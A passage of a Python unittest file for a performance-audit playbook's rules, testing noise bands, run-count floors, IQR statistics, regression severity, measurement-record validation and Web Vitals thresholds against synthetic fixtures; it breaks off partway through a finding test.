"""Self-tests for the perf-audit playbook's deterministic rules (checks.py).

Runs the rules over the #759 fixtures' synthetic lab runs and over small inline
cases, without a browser, a benchmark, a model or a network. The statuses, run
states and area verdicts the rules give must match expectations.json; a delta
inside the A/A noise band is inconclusive; a measurement below its floor is Not
assessed; a record without its tool, versions, run count, spread or environment
is refused; no command targets a host that is not loopback.

Run-time isolation (isolate.py) is tested in isolate.test.py; here only the
rules checks.py applies to it: every measured command outside Setup runs under
`isolate.py run`, a lab record names its isolation, sets measured under different
isolation are not compared, and a probe that said `unavailable` leaves the lab
rows Not assessed.

Needs only the standard library.

Run: python3 -B skills/engineering/perf-audit/playbook.test.py
"""

from __future__ import annotations

import copy
import importlib.util
import json
import re
import shutil
import subprocess
import sys
import tempfile
import time
import unittest
from importlib.machinery import SourceFileLoader
from pathlib import Path
from types import ModuleType
from typing import Any, ClassVar, cast

HERE = Path(__file__).resolve().parent


def load_module(name: str, path: Path) -> ModuleType:
    spec = importlib.util.spec_from_file_location(name, path)
    assert spec is not None and spec.loader is not None
    module = importlib.util.module_from_spec(spec)
    sys.modules[name] = module
    cast(SourceFileLoader, spec.loader).exec_module(module)
    return module


# By path: other audit skills have modules named `checks` and `fixtures` too.
checks = load_module("perf_audit_checks_under_test", HERE / "checks.py")
fixtures = load_module(
    "perf_audit_fixtures_for_playbook", HERE / "evals" / "fixtures.py"
)

EXPECTATIONS = json.loads((HERE / "evals" / "expectations.json").read_text())
CATALOG = EXPECTATIONS["checks"]
FIXTURES = EXPECTATIONS["fixtures"]
REASONS = EXPECTATIONS["reasons"]
FIXTURE_NAMES = sorted(FIXTURES)
# The fixtures that measured something; the others have no lab runs.
MEASURED_NAMES = [n for n in FIXTURE_NAMES if FIXTURES[n]["comparison"]]
LAB = "lab-lcp-regression"


def lab_runs(name: str) -> dict[str, list[int]]:
    """The fixture's synthetic lab runs, by measurement id, without running git."""
    for _message, files in fixtures._BUILDERS[name]():
        if "perf/lab-results.json" in files:
            data = json.loads(files["perf/lab-results.json"][0])
            return {
                m["id"]: [r["lcp_ms"] for r in m["runs"]] for m in data["measurements"]
            }
    raise AssertionError(f"{name} has no lab results")


def run_input(name: str) -> dict[str, Any]:
    """The `evaluate` input a run of this fixture would hand the script."""
    exp = FIXTURES[name]
    if not exp["comparison"]:
        # The probe said `unavailable`: the lab row is a gap with the probe's reason.
        return {
            "budget": exp["inputs"]["budget"],
            "comparisons": [
                {
                    "check_id": LAB,
                    "klass": "page-load",
                    "metric": "lcp_ms",
                    "missing": "isolation",
                    "why": exp["inputs"]["isolation_reason"],
                }
            ],
            "findings": exp["findings_json"]["findings"],
        }
    runs = lab_runs(name)
    measurements = [
        {
            "id": m["id"],
            "role": m["role"],
            "tool": m["tool"],
            "tool_versions": m["tool_versions"],
            "environment": m["environment"],
            "build": m["build"],
            "cache": m["cache"],
            "runs": runs[m["id"]],
        }
        for m in exp["measurements"]
    ]
    row = next(c for c in exp["checks"] if c["check_id"] == LAB)
    return {
        "budget": exp["inputs"]["budget"],
        "comparisons": [
            {
                "check_id": LAB,
                "klass": "page-load",
                "metric": "lcp_ms",
                "measurements": measurements,
                "static": "static" in row["evidence"],
            }
        ],
        "findings": exp["findings_json"]["findings"],
    }


def row_of(result: dict, check_id: str) -> dict:
    return next(r for r in result["checks"] if r["check_id"] == check_id)


def record(**over: Any) -> dict[str, Any]:
    """A complete page-load record (the first fixture's baseline), then adjusted."""
    base = copy.deepcopy(FIXTURES["lcp-regression"]["measurements"][0])
    base.update(over)
    return base


def comparison(runs: dict[str, list[int]], **over: Any) -> dict[str, Any]:
    """A page-load comparison over {role: runs}, with the other fields filled in."""
    out: dict[str, Any] = {
        "check_id": LAB,
        "klass": "page-load",
        "metric": "lcp_ms",
        "measurements": [
            {
                "id": role,
                "role": role,
                "tool": "lighthouse",
                "tool_versions": {"lighthouse": "1.0.0", "chromium": "2.0.0"},
                "environment": {"isolation": "netns"},
                "build": "1.0.0",
                "cache": "cold",
                "runs": values,
            }
            for role, values in runs.items()
        ],
    }
    out.update(over)
    return out


def evaluate_one(c: dict[str, Any], **over: Any) -> dict[str, Any]:
    return checks.evaluate({"comparisons": [c], **over})


FIVE = [100, 110, 120, 130, 140]
# Spread (IQR) 20 and median 120 for each set below, so the band is 20 unless a
# test shifts the repeat.
CLEAN = {"baseline": FIVE, "baseline-repeat": FIVE}


class CatalogAgreesWithTheFixtures(unittest.TestCase):
    def test_the_checks_are_the_fixtures_checks_in_order(self):
        result = checks.evaluate(run_input("lcp-regression"))
        self.assertEqual([r["check_id"] for r in result["checks"]], list(CATALOG))

    def test_each_check_is_of_the_kind_the_fixtures_name(self):
        for check_id, spec in CATALOG.items():
            with self.subTest(check_id):
                self.assertEqual(
                    checks.check_kind(check_id),
                    spec["method"],
                )

    def test_the_thresholds_and_lab_only_metrics_are_the_fixtures(self):
        vitals = EXPECTATIONS["web_vitals"]
        self.assertEqual(
            checks.VITALS, {k: v["max"] for k, v in vitals["thresholds"].items()}
        )
        self.assertEqual(list(checks.LAB_ONLY), vitals["lab_only_metrics"])

    def test_the_page_load_floor_and_reasons_are_the_fixtures(self):
        self.assertEqual(
            checks.FLOORS["page-load"]["runs"],
            EXPECTATIONS["floors"]["page-load"]["lab_runs"],
        )
        self.assertEqual(checks.BELOW_FLOOR_REASON["page-load"], REASONS["below-floor"])
        self.assertEqual(checks.INCONCLUSIVE_REASON, REASONS["inconclusive"])
        self.assertEqual(checks.NO_FIELD_REASON, REASONS["no-field-data"])

    def test_each_outcome_maps_to_the_status_the_fixtures_give(self):
        for outcome, status in EXPECTATIONS["outcomes"].items():
            with self.subTest(outcome):
                self.assertEqual(checks.STATUS_OF[outcome], status)

    def test_the_noise_band_is_the_fixtures_formula(self):
        for name in MEASURED_NAMES:
            runs = lab_runs(name)
            with self.subTest(name):
                self.assertEqual(
                    checks.noise_band(runs["baseline-a"], runs["baseline-a-prime"]),
                    FIXTURES[name]["comparison"]["noise_band_ms"],
                )


class FloorTests(unittest.TestCase):
    CASES = (
        # class, runs, warm-ups, meets the floor
        ("micro", 9, 3, False),
        ("micro", 10, 3, True),
        ("micro", 10, 2, False),
        ("micro", 50, 3, True),
        ("request", 29, 1, False),
        ("request", 30, 1, True),
        ("request", 30, 0, False),
        ("page-load", 4, 0, False),
        ("page-load", 5, 0, True),
        ("page-load", 0, 0, False),
    )

    def test_a_set_meets_its_class_floor_only_at_or_above_it(self):
        for klass, runs, warmups, want in self.CASES:
            with self.subTest(klass=klass, runs=runs, warmups=warmups):
                self.assertEqual(checks.meets_floor(klass, runs, warmups), want)

    def test_an_unknown_class_is_an_error_not_a_default(self):
        with self.assertRaises(ValueError):
            checks.meets_floor("soak", 100, 5)

    def test_every_class_names_its_floor_in_its_below_floor_reason(self):
        for klass, floor in checks.FLOORS.items():
            with self.subTest(klass):
                self.assertIn(str(floor["runs"]), checks.BELOW_FLOOR_REASON[klass])


class StatisticsTests(unittest.TestCase):
    def test_median_iqr_and_percentiles_use_the_inclusive_method(self):
        values = list(range(1, 101))
        self.assertEqual(checks.median(values), 50.5)
        self.assertEqual(checks.iqr([1, 2, 3, 4, 5]), 2)
        self.assertEqual(checks.percentile(values, 95), 95.05)

    def test_a_request_summary_has_p95_and_p99_only_from_1000_samples(self):
        small = checks.summary(list(range(999)), "request", "ms")
        self.assertEqual(small["run_count"], 999)
        self.assertIn("p95", small)
        self.assertNotIn("p99", small)
        self.assertIn("p99", checks.summary(list(range(1000)), "request", "ms"))

    def test_a_page_load_summary_is_median_and_iqr_only(self):
        out = checks.summary(FIVE, "page-load", "lcp_ms")
        self.assertEqual(out["median"], {"lcp_ms": 120})
        self.assertEqual(out["spread"], {"statistic": "iqr", "lcp_ms": 20})
        self.assertNotIn("p95", out)

    def test_bad_input_is_an_error_never_a_number(self):
        for label, call in (
            ("one value", lambda: checks.iqr([5])),
            ("empty", lambda: checks.median([])),
            ("nan", lambda: checks.median([1, float("nan")])),
            ("bool", lambda: checks.median([1, True])),
            ("text", lambda: checks.median([1, "2"])),
            ("percentile 0", lambda: checks.percentile([1, 2], 0)),
        ):
            with self.subTest(label), self.assertRaises((ValueError, TypeError)):
                call()


class ClassifierTests(unittest.TestCase):
    """AC-10-3: a change inside the measured noise is inconclusive."""

    CASES = (
        # band, delta, outcome
        (50, 0, "inconclusive"),
        (50, 49, "inconclusive"),
        (50, 50, "inconclusive"),  # on the edge
        (50, 50.5, "regression"),
        (50, 51, "regression"),
        (50, 1160, "regression"),
        (50, -49, "inconclusive"),
        (50, -50, "inconclusive"),  # on the edge, the other way
        (50, -51, "improvement"),
        (50, -1160, "improvement"),
        (0, 0, "inconclusive"),  # zero spread still needs a real change
        (0, 1, "regression"),
        (0, -1, "improvement"),
        (0.5, 0.5, "inconclusive"),
        (0.5, 0.51, "regression"),
    )

    def test_a_delta_is_judged_against_the_band_in_both_directions(self):
        for band, delta, want in self.CASES:
            with self.subTest(band=band, delta=delta):
                self.assertEqual(checks.classify(band, delta), want)

    def test_a_negative_band_or_a_non_number_is_an_error(self):
        for band, delta in ((-1, 0), (float("nan"), 1), (1, float("inf")), (True, 1)):
            with (
                self.subTest(band=band, delta=delta),
                self.assertRaises((ValueError, TypeError)),
            ):
                checks.classify(band, delta)

    def test_the_band_is_the_widest_of_the_aa_difference_and_the_two_spreads(self):
        wide_repeat = [x + 70 for x in FIVE]  # shifts the median by 70
        spreading = [100, 100, 100, 160, 160]  # IQR 60
        cases = (
            ("identical sets: no band", FIVE, FIVE, 20),
            ("the A/A median difference", FIVE, wide_repeat, 70),
            ("a spread wider than the difference", FIVE, spreading, 60),
            ("constant sets", [7] * 5, [7] * 5, 0),
        )
        for label, a, ap, want in cases:
            with self.subTest(label):
                self.assertEqual(checks.noise_band(a, ap), want)
                self.assertEqual(checks.noise_band(ap, a), want)

    def test_the_fixtures_deltas_classify_as_expected(self):
        for name in MEASURED_NAMES:
            comp = FIXTURES[name]["comparison"]
            if comp["delta_ms"] is None:
                continue
            with self.subTest(name):
                self.assertEqual(
                    checks.classify(comp["noise_band_ms"], comp["delta_ms"]),
                    comp["outcome"],
                )

    def test_a_change_inside_the_band_is_not_assessed_and_not_a_finding_or_a_pass(self):
        # Candidate median 124 against baseline 120: inside a band of 20.
        runs = {**CLEAN, "candidate": [x + 4 for x in FIVE]}
        result = evaluate_one(comparison(runs), field={})
        row = row_of(result, LAB)
        self.assertEqual(
            (row["status"], row["outcome"], row["reason"]),
            ("not-assessed", "inconclusive", checks.INCONCLUSIVE_REASON),
        )
        self.assertEqual(result["comparisons"][0]["outcome"], "inconclusive")
        self.assertEqual(result["run_state"], "partial")
        self.assertEqual(result["areas"]["performance"]["verdict"], "not_assessed")

    def test_a_change_beyond_the_band_is_a_regression_or_an_improvement(self):
        for label, shift, status, outcome in (
            ("slower", 50, "fail", "regression"),
            ("faster", -50, "pass", "improvement"),
        ):
            with self.subTest(label):
                runs = {**CLEAN, "candidate": [x + shift for x in FIVE]}
                row = row_of(evaluate_one(comparison(runs)), LAB)
                self.assertEqual((row["status"], row["outcome"]), (status, outcome))


class MeasurementRecordTests(unittest.TestCase):
    """AC-10-2: every record has tool, version, runs, variance and environment."""

    def test_every_fixture_measurement_is_a_complete_record(self):
        for name in FIXTURE_NAMES:
            for m in FIXTURES[name]["measurements"]:
                with self.subTest(fixture=name, id=m["id"]):
                    self.assertEqual(checks.validate_measurement(m), [])

    def test_a_record_missing_a_field_is_refused_naming_it(self):
        cases = [
            ("tool", "tool"),
            ("role", "role"),
            ("tool_versions", "tool_versions"),
            ("build", "build"),
            ("cache", "cache"),
            ("run_count", "run_count"),
            ("median", "median"),
            ("spread", "spread"),
        ]
        for field, named in cases:
            with self.subTest(field):
                bad = record()
                del bad[field]
                problems = checks.validate_measurement(bad)
                self.assertTrue(problems)
                self.assertTrue(any(named in p for p in problems), problems)

    def test_a_record_with_an_unusable_value_is_refused(self):
        cases = [
            ("blank tool", {"tool": " "}, "tool"),
            (
                "no version for the tool",
                {"tool_versions": {"chromium": "1"}},
                "no version for lighthouse",
            ),
            (
                "empty version",
                {"tool_versions": {"lighthouse": "", "chromium": "1"}},
                "tool_versions",
            ),
            (
                "no environment: only the tool is versioned",
                {"tool_versions": {"lighthouse": "1"}},
                "environment",
            ),
            ("unknown cache state", {"cache": "tepid"}, "cache"),
            ("zero runs", {"run_count": 0}, "run_count"),
            ("a bool for the count", {"run_count": True}, "run_count"),
            ("a text count", {"run_count": "5"}, "run_count"),
            ("unknown role", {"role": "control"}, "role"),
            ("empty median", {"median": {}}, "median"),
            ("text median", {"median": {"lcp_ms": "1850"}}, "median"),
            ("no spread statistic", {"spread": {"lcp_ms": 5}}, "spread.statistic"),
            (
                "a spread that is not an IQR",
                {"spread": {"statistic": "stdev", "lcp_ms": 5}},
                "spread.statistic",
            ),
            ("no spread value", {"spread": {"statistic": "iqr"}}, "spread"),
            (
                "negative spread",
                {"spread": {"statistic": "iqr", "lcp_ms": -1}},
                "spread",
            ),
        ]
        for label, over, named in cases:
            with self.subTest(label):
                problems = checks.validate_measurement(record(**over))
                self.assertTrue(any(named in p for p in problems), problems)

    def test_micro_and_request_records_need_their_warm_ups_and_summary(self):
        for klass in ("micro", "request"):
            base = record(warmups=checks.FLOORS[klass]["warmups"])
            if klass == "request":
                base["p95"] = {"lcp_ms": 2000}
            with self.subTest(klass=klass, case="complete"):
                self.assertEqual(checks.validate_measurement(base, klass), [])
            with self.subTest(klass=klass, case="warm-ups"):
                no_warmups = {k: v for k, v in base.items() if k != "warmups"}
                problems = checks.validate_measurement(no_warmups, klass)
                self.assertTrue(any("warmups" in p for p in problems), problems)
        with self.subTest("request without p95"):
            no_p95 = record(warmups=1)
            problems = checks.validate_measurement(no_p95, "request")
            self.assertTrue(any("p95" in p for p in problems), problems)

    def test_p99_is_refused_below_1000_samples(self):
        request = record(warmups=1, p95={"lcp_ms": 2}, p99={"lcp_ms": 3})
        request["run_count"] = 999
        self.assertTrue(
            any("p99" in p for p in checks.validate_measurement(request, "request"))
        )
        request["run_count"] = 1000
        self.assertEqual(checks.validate_measurement(request, "request"), [])

    def test_a_target_must_be_loopback(self):
        cases = [
            ("http://127.0.0.1:3000/", True),
            ("http://localhost:4173/page", True),
            ("http://[::1]:8080/", True),
            ("https://example.com/", False),
            ("http://localhost.example.com/", False),
            ("http://10.0.0.5:3000/", False),
        ]
        for target, ok in cases:
            with self.subTest(target):
                problems = checks.validate_measurement(record(target=target))
                self.assertEqual(not problems, ok, problems)

    def test_evaluate_refuses_an_incomplete_measurement_instead_of_deciding(self):
        runs = {**CLEAN, "candidate": FIVE}
        bad = comparison(runs)
        del bad["measurements"][0]["build"]
        with self.assertRaises(ValueError):
            evaluate_one(bad)

    def test_evaluate_emits_the_records_the_fixtures_expect(self):
        for name in MEASURED_NAMES:
            with self.subTest(name):
                out = checks.evaluate(run_input(name))
                self.assertEqual(
                    out["comparisons"][0]["records"], FIXTURES[name]["measurements"]
                )


class FieldRowTests(unittest.TestCase):
    def test_no_field_data_is_not_applicable_and_never_failed(self):
        for metric in checks.VITALS:
            with self.subTest(metric):
                self.assertEqual(
                    checks.decide_field(metric, None),
                    ("not-applicable", "no-field-data", "No field data"),
                )

    def test_field_data_is_judged_at_p75_against_the_good_threshold(self):
        cases = [
            ("lcp", 2500, "pass"),
            ("lcp", 2501, "fail"),
            ("inp", 200, "pass"),
            ("inp", 201, "fail"),
            ("cls", 0.1, "pass"),
            ("cls", 0.11, "fail"),
        ]
        for metric, p75, status in cases:
            with self.subTest(metric=metric, p75=p75):
                self.assertEqual(checks.decide_field(metric, p75)[0], status)

    def test_a_lab_metric_never_fills_a_field_row(self):
        with self.assertRaisesRegex(ValueError, "TBT is not INP"):
            checks.decide_field("tbt", 120)
        with self.assertRaisesRegex(ValueError, "TBT is not INP"):
            checks.evaluate({"field": {"tbt": 120}})
        with self.assertRaises(ValueError):
            checks.check_kind("field-tbt")

    def test_a_non_vital_is_an_error_not_a_default(self):
        with self.assertRaises(ValueError):
            checks.decide_field("fcp", 1000)

    def test_evaluate_uses_field_data_when_there_is_some(self):
        out = checks.evaluate({"field": {"lcp": 2300, "inp": 250}})
        self.assertEqual(
            [(r["check_id"], r["status"]) for r in out["checks"]],
            [
                ("field-lcp", "pass"),
                ("field-inp", "fail"),
                ("field-cls", "not-applicable"),
            ],
        )


class EvaluateTests(unittest.TestCase):
    def test_every_fixture_gives_its_expected_rows_run_state_and_numbers(self):
        for name in FIXTURE_NAMES:
            exp = FIXTURES[name]
            with self.subTest(name):
                out = checks.evaluate(run_input(name))
                self.assertEqual(
                    out["checks"], [{"area": "performance", **r} for r in exp["checks"]]
                )
                self.assertEqual(out["run_state"], exp["run_state"])
                if not exp["comparison"]:
                    self.assertEqual(out["comparisons"], [])
                    continue
                (comp,) = out["comparisons"]
                want = exp["comparison"]
                self.assertEqual(comp["noise_band"], want["noise_band_ms"])
                self.assertEqual(comp["delta"], want["delta_ms"])
                self.assertEqual(comp["outcome"], want["outcome"])

    def test_every_fixture_gives_its_scorecard_verdict_and_coverage(self):
        for name in FIXTURE_NAMES:
            doc = FIXTURES[name]["findings_json"]
            (card,) = doc["scorecard"]["areas"]
            (cover,) = doc["coverage"]
            with self.subTest(name):
                out = checks.evaluate(run_input(name))
                area = out["areas"]["performance"]
                self.assertEqual(area["verdict"], card["verdict"])
                self.assertEqual(
                    area["not_assessed_reason"], card["not_assessed_reason"]
                )
                self.assertEqual(area["unmatched_failures"], [])
                for key in (
                    "ran",
                    "measured",
                    "browsed",
                    "primary_methods",
                    "skipped_methods",
                ):
                    self.assertEqual(out["coverage"][key], cover[key])

    def test_a_below_floor_set_gets_no_verdict_even_when_it_looks_like_a_regression(
        self,
    ):
        out = checks.evaluate(run_input("below-floor"))
        (comp,) = out["comparisons"]
        self.assertEqual(comp["below_floor"], ["candidate"])
        self.assertIsNone(comp["delta"])
        self.assertEqual(row_of(out, LAB)["status"], "not-assessed")
        self.assertEqual(row_of(out, LAB)["reason"], REASONS["below-floor"])

    def test_the_floor_itself_is_enough(self):
        out = checks.evaluate(run_input("within-noise"))
        self.assertEqual(out["comparisons"][0]["below_floor"], [])
        self.assertEqual(row_of(out, LAB)["outcome"], "inconclusive")

    def test_one_run_short_of_the_floor_is_below_it(self):
        runs = {**CLEAN, "candidate": FIVE[:4]}
        row = row_of(evaluate_one(comparison(runs)), LAB)
        self.assertEqual(
            (row["status"], row["outcome"]), ("not-assessed", "below-floor")
        )

    def test_a_role_the_budget_never_reached_counts_as_zero_runs(self):
        out = evaluate_one(comparison({"baseline": FIVE}), budget="exhausted")
        (comp,) = out["comparisons"]
        self.assertEqual(comp["below_floor"], ["baseline-repeat", "candidate"])
        self.assertIsNone(comp["noise_band"])
        self.assertEqual(row_of(out, LAB)["outcome"], "below-floor")
        self.assertEqual(out["run_state"], "budget-exhausted")

    def test_a_micro_set_needs_its_warm_ups_as_well_as_its_runs(self):
        def micro(warmups: int, count: int) -> dict[str, Any]:
            runs = {r: list(range(count)) for r in checks.ROLES}
            c = comparison(
                runs, check_id="micro-parse", klass="micro", metric="duration_ms"
            )
            for m in c["measurements"]:
                m["warmups"] = warmups
            return c

        for warmups, count, outcome in (
            (3, 10, "inconclusive"),
            (2, 10, "below-floor"),
            (3, 9, "below-floor"),
        ):
            with self.subTest(warmups=warmups, count=count):
                row = row_of(evaluate_one(micro(warmups, count)), "micro-parse")
                self.assertEqual(row["outcome"], outcome)

    def test_the_budget_decides_budget_exhausted_and_gaps_decide_partial(self):
        base = comparison({**CLEAN, "candidate": [x + 50 for x in FIVE]})
        field = {"lcp": 1, "inp": 1, "cls": 0}
        cases = (
            ("budget", {"budget": "exhausted", "field": field}, "budget-exhausted"),
            (
                "a gap",
                {
                    "field": field,
                    "comparisons": [
                        base,
                        {
                            "check_id": "micro-parse",
                            "klass": "micro",
                            "missing": "tool",
                        },
                    ],
                },
                "partial",
            ),
            ("no field data is not a gap", {"field": {}}, "complete"),
            ("all decided", {"field": field}, "complete"),
        )
        for label, over, state in cases:
            with self.subTest(label):
                self.assertEqual(
                    checks.evaluate({"comparisons": [base], **over})["run_state"], state
                )
        with self.assertRaises(ValueError):
            checks.evaluate({"budget": "tight"})

    def test_a_comparison_that_could_not_run_says_why_in_its_own_outcome(self):
        cases = (
            ("tool", {}, "tool-missing", checks.TOOL_MISSING_REASON),
            (
                "tool",
                {"tool": "Lighthouse (Chromium)"},
                "tool-missing",
                "Needs X: Lighthouse (Chromium)",
            ),
            (
                "dependencies",
                {},
                "dependencies-missing",
                "Needs dependencies installed",
            ),
            ("untrusted", {}, "untrusted", "Untrusted not run"),
            ("no-baseline", {}, "no-baseline", "No baseline to compare against"),
        )
        for kind, extra, outcome, reason in cases:
            with self.subTest(kind=kind, extra=extra):
                out = evaluate_one({"check_id": LAB, "missing": kind, **extra})
                row = row_of(out, LAB)
                self.assertEqual(
                    (row["status"], row["outcome"], row["reason"]),
                    ("not-assessed", outcome, reason),
                )
                self.assertEqual(out["run_state"], "partial")
                self.assertFalse(out["coverage"]["measured"])
                self.assertEqual(
                    out["coverage"]["skipped_methods"][0],
                    {"method": LAB, "reason": reason},
                )

    def test_the_fixtures_outcome_labels_are_unchanged_by_the_new_ones(self):
        self.assertTrue(set(EXPECTATIONS["outcomes"]) <= set(checks.STATUS_OF))
        for name in FIXTURE_NAMES:
            with self.subTest(name):
                out = checks.evaluate(run_input(name))
                self.assertEqual(
                    [r["outcome"] for r in out["checks"]],
                    [c["outcome"] for c in FIXTURES[name]["checks"]],
                )

    def test_a_missing_kind_that_is_not_one_of_the_decided_ones_is_refused(self):
        for kind in ("Needs X: Lighthouse", "", "offline", True):
            with self.subTest(kind=kind), self.assertRaises(ValueError):
                evaluate_one({"check_id": LAB, "missing": kind})

    def test_a_tool_that_ran_and_failed_is_error_never_a_pass(self):
        out = evaluate_one(
            {
                "check_id": LAB,
                "error": "lighthouse exited 1: Chrome crashed",
                "measurements": comparison({**CLEAN, "candidate": FIVE})[
                    "measurements"
                ],
            }
        )
        row = row_of(out, LAB)
        self.assertEqual(
            (row["status"], row["reason"]),
            ("error", "lighthouse exited 1: Chrome crashed"),
        )
        self.assertEqual(out["run_state"], "partial")
        self.assertNotEqual(out["areas"]["performance"]["verdict"], "ready")
        self.assertEqual(out["comparisons"], [])

    def test_a_run_that_failed_is_error_whatever_the_run_count(self):
        # A failed Lighthouse run is `error` with the tool's message: not below the
        # floor (the sets may be short or sufficient) and never a verdict.
        for label, candidate in (
            ("sufficient sets", FIVE),
            ("a short candidate set", FIVE[:3]),
            ("no candidate runs", []),
        ):
            with self.subTest(label):
                c = comparison({**CLEAN, "candidate": candidate})
                c["error"] = "lighthouse exited 1: Chrome crashed"
                out = evaluate_one(c)
                row = row_of(out, LAB)
                self.assertEqual(
                    (row["status"], row["outcome"], row["reason"]),
                    ("error", "tool-error", "lighthouse exited 1: Chrome crashed"),
                )
                self.assertEqual(out["run_state"], "partial")

    def test_a_low_regression_is_still_ready_with_fixes_never_ready(self):
        # Delta 22 is beyond the band of 20 and 18% of the baseline median: low.
        runs = {**CLEAN, "candidate": [x + 22 for x in FIVE]}
        c = comparison(runs)
        low = {"check_id": LAB, "severity": "low"}
        out = evaluate_one(c, field={"lcp": 1, "inp": 1, "cls": 0}, findings=[low])
        self.assertEqual(out["comparisons"][0]["severity"], "low")
        self.assertEqual(row_of(out, LAB)["status"], "fail")
        self.assertEqual(out["areas"]["performance"]["verdict"], "ready_with_fixes")

    def test_a_blank_error_or_a_tool_both_missing_and_failed_is_refused(self):
        for label, c in (
            ("blank error", {"check_id": LAB, "error": " "}),
            ("both", {"check_id": LAB, "missing": "tool", "error": "boom"}),
        ):
            with self.subTest(label), self.assertRaises(ValueError):
                evaluate_one(c)

    def test_a_malformed_comparison_is_an_error_not_a_default(self):
        runs = {**CLEAN, "candidate": FIVE}
        cases = (
            (
                "duplicate role",
                comparison({**runs}, measurements=comparison(runs)["measurements"] * 2),
            ),
            ("check of another class", comparison(runs, klass="micro")),
            ("a field id", comparison(runs, check_id="field-lcp")),
            ("an unprefixed id", comparison(runs, check_id="lcp-regression")),
            ("an unknown class", comparison(runs, klass="soak")),
        )
        for label, c in cases:
            with self.subTest(label), self.assertRaises(ValueError):
                evaluate_one(c)

    def test_a_failed_row_without_a_finding_is_never_ready(self):
        runs = {**CLEAN, "candidate": [x + 50 for x in FIVE]}
        out = evaluate_one(comparison(runs))
        area = out["areas"]["performance"]
        self.assertEqual(area["verdict"], "ready_with_fixes")
        self.assertEqual(area["unmatched_failures"], [LAB])

    def test_a_gap_is_never_rolled_up_into_ready(self):
        self.assertEqual(
            checks.area_verdict([], ["No field data"], primary=()),
            ("not_assessed", "No field data"),
        )
        self.assertEqual(
            checks.area_verdict(["low"], ["No field data"], primary=())[0],
            "not_assessed",
        )
        self.assertEqual(
            checks.area_verdict(["low"], [], failures=1, primary=())[0],
            "ready_with_fixes",
        )
        self.assertEqual(
            checks.area_verdict(["high", "blocker"], [], primary=())[0], "not_ready"
        )
        self.assertEqual(checks.area_verdict([], [], primary=()), ("ready", None))
        with self.assertRaises(ValueError):
            checks.area_verdict(["huge"], [], primary=())


class MetricTests(unittest.TestCase):
    def test_thresholds_are_the_web_vitals_good_limits(self):
        self.assertEqual(checks.METRICS["lcp_ms"]["threshold"], checks.VITALS["lcp"])
        self.assertEqual(checks.METRICS["cls"]["threshold"], checks.VITALS["cls"])
        self.assertIsNone(checks.METRICS["tbt_ms"]["threshold"])

    def test_an_unknown_or_misplaced_metric_is_refused_not_left_without_a_threshold(
        self,
    ):
        for metric in ("lcp", "LCP_ms", "inp", "tbt", ""):
            with self.subTest(metric=metric):
                with self.assertRaisesRegex(ValueError, "unknown metric"):
                    checks.regression_severity(metric, 2400, 2600)
                runs = {**CLEAN, "candidate": FIVE}
                with self.assertRaisesRegex(ValueError, "unknown metric"):
                    evaluate_one(comparison(runs, metric=metric))
        runs = {**CLEAN, "candidate": FIVE}
        with self.assertRaisesRegex(ValueError, "not measured for page-load"):
            evaluate_one(comparison(runs, metric="duration_ms"))

    def test_lcp_crossing_its_threshold_is_high_and_tbt_gets_a_correct_band(self):
        self.assertEqual(checks.regression_severity("lcp_ms", 2400, 2600), "high")
        # TBT: a baseline of 200 ms, IQR 20, A/A the same; +50 is beyond the
        # band and over 20% of the baseline, and there is no threshold to cross.
        base = [180, 190, 200, 210, 220]
        runs = {
            "baseline": base,
            "baseline-repeat": base,
            "candidate": [x + 50 for x in base],
        }
        out = evaluate_one(comparison(runs, check_id="lab-tbt", metric="tbt_ms"))
        (comp,) = out["comparisons"]
        self.assertEqual(
            (comp["noise_band"], comp["delta"], comp["outcome"], comp["severity"]),
            (20, 50, "regression", "med"),
        )
        self.assertEqual(
            comp["records"][0]["spread"], {"statistic": "iqr", "tbt_ms": 20}
        )


class CoverageTests(unittest.TestCase):
    def test_measured_and_browsed_are_true_only_when_a_lab_run_backs_a_row(self):
        runs = {**CLEAN, "candidate": FIVE}
        cases = (
            ("sets measured", comparison(runs), True),
            ("only the baseline measured", comparison({"baseline": FIVE[:2]}), True),
            ("the budget ended before any run", comparison({}), False),
            ("empty run lists", comparison({r: [] for r in checks.ROLES}), False),
            ("the tool is missing", {"check_id": LAB, "missing": "tool"}, False),
            ("the tool failed", {"check_id": LAB, "error": "crashed"}, False),
        )
        for label, c, want in cases:
            with self.subTest(label):
                cover = evaluate_one(c, budget="exhausted")["coverage"]
                self.assertEqual(
                    (cover["ran"], cover["measured"], cover["browsed"]), (want,) * 3
                )

    def test_a_run_with_no_comparison_measured_nothing(self):
        cover = checks.evaluate({})["coverage"]
        self.assertEqual(
            (cover["ran"], cover["measured"], cover["browsed"]), (False,) * 3
        )


class SeverityTests(unittest.TestCase):
    """The bands are one ordered rule, so no regression is in two of them."""

    CASES = (
        # metric, baseline median, candidate median, severity
        ("lcp_ms", 2500, 2501, "high"),  # crosses the threshold by the least
        ("lcp_ms", 1850, 3010, "high"),
        ("lcp_ms", 2000, 2500, "med"),  # lands on the threshold: not over it
        ("lcp_ms", 2400, 2500, "low"),
        ("lcp_ms", 2501, 2600, "med"),  # over the threshold already
        ("lcp_ms", 2000, 2400, "med"),  # exactly 20% of the baseline
        ("lcp_ms", 2000, 2399, "low"),
        ("cls", 0.1, 0.11, "high"),
        ("cls", 0.12, 0.13, "med"),
        ("tbt_ms", 100, 120, "med"),  # no threshold: the 20% line alone
        ("tbt_ms", 100, 119, "low"),
        ("tbt_ms", 0, 1, "med"),
    )

    def test_each_regression_is_in_exactly_the_band_its_numbers_give(self):
        for metric, baseline, candidate, want in self.CASES:
            with self.subTest(metric=metric, baseline=baseline, candidate=candidate):
                self.assertEqual(
                    checks.regression_severity(metric, baseline, candidate), want
                )

    def test_a_candidate_that_is_not_slower_has_no_severity(self):
        for candidate in (100, 90):
            with self.subTest(candidate=candidate), self.assertRaises(ValueError):
                checks.regression_severity("lcp_ms", 100, candidate)

    def test_evaluate_gives_the_severity_the_fixture_finding_carries(self):
        out = checks.evaluate(run_input("lcp-regression"))
        (finding,) = FIXTURES["lcp-regression"]["findings_json"]["findings"]
        self.assertEqual(out["comparisons"][0]["severity"], finding["severity"])
        for name in ("within-noise", "below-floor"):
            with self.subTest(name):
                self.assertIsNone(
                    checks.evaluate(run_input(name))["comparisons"][0]["severity"]
                )


class FindingTests(unittest.TestCase):
    @staticmethod
    def finding(**over: Any) -> dict[str, Any]:
        base = copy.deepcopy(FIXTURES["lcp-regression"]["findings_json"]["findings"][0])
        base.update(over)
        return base

    def test_every_fixture_finding_is_sound(self):
        for name in FIXTURE_NAMES:
            for f in FIXTURES[name]["findings_json"]["findings"]:
                with self.subTest(fixture=name, id=f["id"]):
